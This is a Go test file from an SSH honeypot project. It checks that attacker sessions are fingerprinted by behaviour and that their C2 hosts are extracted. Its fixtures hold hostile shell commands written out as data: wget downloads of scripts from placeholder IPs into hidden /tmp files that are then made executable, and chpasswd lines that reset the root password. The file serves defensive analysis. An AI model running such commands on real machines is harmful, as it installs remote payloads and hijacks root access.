package fingerprint

import (
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
)

func TestSameBotDifferentC2AndCanariesSharePersonalityHash(t *testing.T) {
	b1 := &ingest.SessionBundle{
		Events: []ingest.Event{
			{Kind: "cmd", Input: "echo 98127412; uname -a"},
			{Kind: "cmd", Input: "wget http://198.51.100.4/bins.sh -O /tmp/.x8f92a && chmod +x /tmp/.x8f92a"},
			{Kind: "cmd", Input: "echo 'root:Sup3rS3cret!' | chpasswd"},
		},
	}
	b2 := &ingest.SessionBundle{
		Events: []ingest.Event{
			{Kind: "cmd", Input: "echo 'root:OtherPass99' | chpasswd"},
			{Kind: "cmd", Input: "wget http://203.0.113.99/dropper.sh -O /tmp/.k91z00 && chmod +x /tmp/.k91z00"},
			{Kind: "cmd", Input: "echo 11223344; uname -a"},
		},
	}

	r1 := Compute(b1)
	r2 := Compute(b2)

	if r1.PersonalityHash != r2.PersonalityHash {
		t.Fatalf("expected matching personality hashes:\nr1=%s (%q)\nr2=%s (%q)", r1.PersonalityHash, r1.CanonicalText, r2.PersonalityHash, r2.CanonicalText)
	}
	if r1.ExactHash == r2.ExactHash {
		t.Fatalf("expected different exact hashes for different C2 URLs")
	}
	if len(r1.C2Hosts) != 1 || r1.C2Hosts[0] != "198.51.100.4" {
		t.Fatalf("expected C2 host 198.51.100.4, got %v", r1.C2Hosts)
	}
	if !r1.NeedsLLMRoast {
		t.Fatalf("expected NeedsLLMRoast=true for command-bearing session")
	}
}

func TestZeroCommandSessionGetsStaticDoorbellDitcher(t *testing.T) {
	res := Compute(&ingest.SessionBundle{
		AuthMethod:    "password",
		ClientVersion: "SSH-2.0-libssh2_1.8.0",
	})
	if res.NeedsLLMRoast {
		t.Fatalf("expected NeedsLLMRoast=false for empty session")
	}
	if res.StaticName != "The Doorbell Ditcher" {
		t.Fatalf("unexpected static name %q", res.StaticName)
	}
}
